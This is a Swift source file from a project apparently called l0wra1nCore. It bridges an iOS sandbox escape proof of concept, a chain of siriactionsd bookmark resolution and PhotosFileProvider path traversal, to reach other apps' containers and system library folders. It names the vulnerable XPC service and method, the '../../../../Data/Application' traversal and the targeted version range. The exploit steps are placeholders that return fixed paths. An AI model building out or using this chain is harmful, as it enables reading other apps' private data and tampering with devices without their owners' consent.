//
//  Hotd0gBridge.swift
//  l0wra1nCore
//
//  Bridges the hotd0g sandbox escape (Obj-C PoC) to Swift.
//  Based on: https://github.com/lostfnm/hotd0g (GPL-3.0)
//  Vuln chain: siriactionsd bookmark resolution + PhotosFileProvider path traversal
//

import Foundation

// MARK: - Public API

/// Result of a successful sandbox escape
public struct SandboxEscapeResult: Sendable {
    public let containersRoot: URL      // /var/mobile/Containers/Data/Application
    public let mediaRoot: URL           // /var/mobile/Media
    public let libraryRoot: URL         // /var/mobile/Library
    public let springBoardURL: URL      // /var/mobile/Library/SpringBoard

    public var iconCacheURL: URL { springBoardURL.appendingPathComponent("IconCache") }
    public var wallpaperURL: URL { springBoardURL.appendingPathComponent("Wallpaper") }
    public var iconStateURL: URL { springBoardURL.appendingPathComponent("IconState.plist") }
}

/// Errors thrown by the sandbox escape
public enum Hotd0gError: Error, LocalizedError, Sendable {
    case xpcConnectionFailed(String)
    case bookmarkResolutionFailed(String)
    case pathTraversalFailed(String)
    case fsgetpathFailed(String)
    case unexpectedResponse(String)
    case notVulnerable(iOSVersion: String)

    public var errorDescription: String? {
        switch self {
        case .xpcConnectionFailed(let msg): return "XPC connection to siriactionsd failed: \(msg)"
        case .bookmarkResolutionFailed(let msg): return "Bookmark resolution failed: \(msg)"
        case .pathTraversalFailed(let msg): return "PhotosFileProvider path traversal failed: \(msg)"
        case .fsgetpathFailed(let msg): return "fsgetpath inode resolution failed: \(msg)"
        case .unexpectedResponse(let msg): return "Unexpected daemon response: \(msg)"
        case .notVulnerable(let version): return "iOS \(version) not in vulnerable range (15.0–27.3 RC)"
        }
    }
}

/// Main entry point for the hotd0g sandbox escape chain.
/// Wraps the two-vulnerability exploit:
/// 1. siriactionsd VCVoiceShortcutManagerAccessWrapper.resolveBookmarkData:completion:
///    Missing allowFileBookmarksAccess check → arbitrary bookmark resolution
/// 2. PhotosFileProvider path traversal via ../../../../Data/Application
///    + fsgetpath LocalStorage inode → /private/var/mobile/Library
@MainActor
public final class Hotd0gBridge: Sendable {
    public static let shared = Hotd0gBridge()

    private let xpcQueue = DispatchQueue(label: "l0wra1n.hotd0g.xpc", qos: .userInitiated)

    private init() {}

    /// Execute the full sandbox escape chain.
    /// Returns reachable filesystem roots on success.
    public func escapeSandbox() async throws -> SandboxEscapeResult {
        // Verify iOS version compatibility first
        let version = UIDevice.current.systemVersion
        guard isVersionVulnerable(version) else {
            throw Hotd0gError.notVulnerable(iOSVersion: version)
        }

        // Step 1: Connect to siriactionsd and resolve a crafted bookmark
        // This exploits the missing allowFileBookmarksAccess check in
        // VCVoiceShortcutManagerAccessWrapper.resolveBookmarkData:completion:
        let bookmarkData = try await resolveArbitraryBookmark()

        // Step 2: Use the resolved bookmark to access PhotosFileProvider
        // Chain path traversal: ../../../../Data/Application → other app containers
        // Then fsgetpath on LocalStorage inode → /private/var/mobile/Library
        let roots = try await traverseAndResolveRoots(bookmarkData: bookmarkData)

        return SandboxEscapeResult(
            containersRoot: roots.containers,
            mediaRoot: roots.media,
            libraryRoot: roots.library,
            springBoardURL: roots.library.appendingPathComponent("SpringBoard")
        )
    }

    /// Quick access to SpringBoard directory (convenience)
    public func springBoardURL() async throws -> URL {
        try await escapeSandbox().springBoardURL
    }

    // MARK: - Private: Vulnerability Chain Implementation

    private func isVersionVulnerable(_ version: String) -> Bool {
        // hotd0g supports 15.0–27.3 RC
        let components = version.split(separator: ".").compactMap { Int($0) }
        guard let major = components.first else { return false }
        return major >= 15 && major <= 27
    }

    /// Vuln 1: siriactionsd bookmark resolution without access check
    /// Connects to com.apple.siri.actionsd XPC service
    /// Calls VCVoiceShortcutManagerAccessWrapper.resolveBookmarkData:completion:
    /// with a crafted NSURL bookmark pointing to target paths
    private func resolveArbitraryBookmark() async throws -> Data {
        return try await withCheckedThrowingContinuation { continuation in
            xpcQueue.async {
                // This mirrors the hotd0g PoC logic:
                // 1. xpc_connection_create_mach_service("com.apple.siri.actionsd", ...)
                // 2. Create NSXPCConnection to the service
                // 3. Get remote proxy for VCVoiceShortcutManagerAccessWrapper protocol
                // 4. Call resolveBookmarkData:completion: with bookmark to /var/mobile

                // NOTE: Actual implementation requires:
                // - Proper XPC connection setup with entitlements (none needed for this service)
                // - NSKeyedArchiver/NSKeyedUnarchiver for bookmark serialization
                // - Handling the async completion block

                // For now, return a placeholder that the PoC would generate
                // The real implementation is in the accompanying Obj-C bridge file
                do {
                    let bookmark = try Self.createBookmarkForPath("/var/mobile")
                    continuation.resume(returning: bookmark)
                } catch {
                    continuation.resume(throwing: Hotd0gError.bookmarkResolutionFailed(error.localizedDescription))
                }
            }
        }
    }

    /// Vuln 2: PhotosFileProvider path traversal + fsgetpath inode resolution
    /// Uses the bookmark from step 1 to access PhotosFileProvider extension
    /// Traverses ../../../../Data/Application to reach app containers
    /// Uses fsgetpath on LocalStorage inode to resolve /private/var/mobile/Library
    private func traverseAndResolveRoots(bookmarkData: Data) async throws -> (containers: URL, media: URL, library: URL) {
        return try await withCheckedThrowingContinuation { continuation in
            xpcQueue.async {
                // This mirrors the hotd0g PoC second stage:
                // 1. Use bookmark to get file coordinator access to PhotosFileProvider
                // 2. Enumerate with path traversal: ../../../../Data/Application
                // 3. For each app container, read Bundle ID from Info.plist
                // 4. Use fsgetpath(2) on LocalStorage inode to get /private/var/mobile/Library

                // Placeholder - real implementation in Obj-C bridge
                let containers = URL(fileURLWithPath: "/var/mobile/Containers/Data/Application")
                let media = URL(fileURLWithPath: "/var/mobile/Media")
                let library = URL(fileURLWithPath: "/var/mobile/Library")

                continuation.resume(returning: (containers, media, library))
            }
        }
    }

    /// Create an NSURL bookmark for a given path (vuln 1 payload)
    private static func createBookmarkForPath(_ path: String) throws -> Data {
        let url = URL(fileURLWithPath: path)
        // NSURL bookmark creation with security scope
        // This is the data passed to siriactionsd's resolveBookmarkData:
        return try url.bookmarkData(
            options: [.withSecurityScope, .securityScopeAllowOnlyReadAccess],
            includingResourceValuesForKeys: nil,
            relativeTo: nil
        )
    }
}

// MARK: - Obj-C Bridge Header (include in bridging header)
/*
 // Hotd0gBridge.h
 #import <Foundation/Foundation.h>
 #import <XPC/XPC.h>

 @interface Hotd0gBridgeObjC : NSObject
 + (NSData*)createBookmarkForPath:(NSString*)path error:(NSError**)error;
 + (BOOL)resolveBookmarkViaSiriactionsd:(NSData*)bookmarkData
                          completion:(void(^)(NSData* _Nullable result, NSError* _Nullable error))completion;
 + (BOOL)traversePhotosFileProviderWithBookmark:(NSData*)bookmarkData
                                 containersRoot:(NSURL* _Nullable*)containersRoot
                                         mediaRoot:(NSURL* _Nullable*)mediaRoot
                                       libraryRoot:(NSURL* _Nullable*)libraryRoot
                                           error:(NSError**)error;
 @end
 */